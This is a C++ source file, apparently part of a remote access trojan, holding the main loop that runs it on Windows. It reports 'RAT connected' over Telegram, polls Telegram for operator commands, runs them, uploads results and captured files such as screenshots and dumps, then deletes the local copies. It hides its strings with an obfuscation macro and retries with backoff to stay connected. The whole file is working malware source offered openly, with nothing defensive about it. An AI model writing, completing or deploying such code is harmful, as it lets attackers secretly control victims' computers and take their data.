// rat/rat.cpp
#include "rat.hpp"
#include "commands.hpp"
#include "../util/telegram.hpp"
#include "../util/xstr.hpp"
#include <windows.h>
#include <filesystem>

namespace fs = std::filesystem;
namespace rat {

void run_loop() {
    tg::send_message(XS("🟢 <b>RAT connected</b>\nSend <code>!help</code>"));

    int fail_count = 0;

    while (true) {
        std::string cmd;
        try {
            cmd = tg::poll_command(30);
        } catch (...) {
            ++fail_count;
            // Backoff exponentiel plafonné à 60s
            int delay = min(1000 * (1 << min(fail_count, 6)), 60000);
            Sleep(static_cast<DWORD>(delay));
            continue;
        }
        fail_count = 0;

        if (cmd.empty()) { Sleep(500); continue; }

        CommandResult result;
        try {
            result = dispatch(cmd);
        } catch (...) {
            tg::send_message(XS("❌ Crash on: ") + cmd);
            continue;
        }

        if (!result.file_to_send.empty()) {
            tg::send_file(result.file_to_send,
                          result.success ? XS("✅ File") : XS("❌ File"));
            // Nettoyage fichiers temporaires (screenshots, dumps)
            std::error_code ec;
            fs::path fp(result.file_to_send);
            if (fp.parent_path() == fs::temp_directory_path(ec))
                fs::remove(fp, ec);
        } else {
            std::string out = (result.success ? XS("✅ ") : XS("❌ ")) + result.output;
            // Découpe en blocs de 4000 chars (limite Telegram)
            for (size_t i = 0; i < out.size(); i += 4000)
                tg::send_message(out.substr(i, 4000));
        }

        Sleep(200);
    }
}

} // namespace rat